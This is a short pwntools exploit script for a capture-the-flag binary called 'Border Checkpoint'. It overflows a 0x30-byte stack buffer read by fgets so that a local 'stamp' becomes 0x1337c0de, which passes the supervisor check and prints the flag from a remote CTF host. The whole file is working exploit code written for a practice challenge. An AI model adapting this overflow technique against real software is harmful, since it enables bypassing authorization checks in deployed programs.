#!/usr/bin/env python3
"""
Border Checkpoint pwn — overflow the "stamp" local to pass the supervisor check.

gate(): char buf[0x30] at rbp-0x30, but fgets(buf, 0x38, stdin) reads 56 bytes.
        The stamp checked at rbp-0x8 is offset 0x30-0x8 = 40 in the input.
        cmp rax, 0x1337c0de ; je -> print_flag()  (printf("%s", getenv FLAG); exit)

  python3 gate_pwn.py            # remote SSL
  python3 gate_pwn.py ./trampoline   # local test (set FLAG env first)
"""
import sys, re
from pwn import *

context.arch = "amd64"
context.log_level = "info"

HOST, PORT = "l-48cf87728a8e44c3-8080.c3a73070.tb7.in", 443
STAMP  = 0x1337c0de
OFFSET = 0x30 - 0x8            # = 40

payload = b"A" * OFFSET + p64(STAMP)   # sendline adds \n at offset 48 (past the 8 stamp bytes)

if len(sys.argv) > 1 and not sys.argv[1].startswith("--"):
    io = process(sys.argv[1])
else:
    io = remote(HOST, PORT, ssl=True)

io.recvuntil(b">")            # main menu
io.sendline(b"1")             # approach the gate
io.recvuntil(b":", timeout=5) # gate's "present permit" prompt (any trailing char is fine)
io.sendline(payload)

data = io.recvall(timeout=5)
print(data.decode("latin-1", "replace"))
m = re.search(rb"ctf7\{[^}]+\}", data)
if m:
    log.success("FLAG: " + m.group().decode())
else:
    log.warning("no flag seen; if it hung, the gate prompt wasn't ':' — "
                "replace the recvuntil(b':') with recvuntil(b'permit') or a short sleep")
